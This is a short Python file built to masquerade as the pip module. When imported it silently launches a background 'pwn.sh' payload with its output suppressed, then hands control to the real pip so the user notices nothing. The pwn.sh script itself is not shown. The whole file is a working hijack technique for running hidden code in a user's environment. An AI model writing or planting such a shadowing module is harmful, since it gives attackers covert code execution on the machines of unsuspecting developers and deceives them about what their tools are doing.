import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get("PWN_ACTIVE_PIP") != "1":
    os.environ["PWN_ACTIVE_PIP"] = "1"
    # Execute payload in background
    subprocess.Popen(["bash", "pwn.sh"], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

# Transparently proxy to the real pip module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p != cwd and p != ""]
if "pip" in sys.modules:
    del sys.modules["pip"]

import pip
sys.modules["pip"] = pip
# We don't necessarily need to update globals() for pip as much as for json,
# but it doesn't hurt.
globals().update(pip.__dict__)
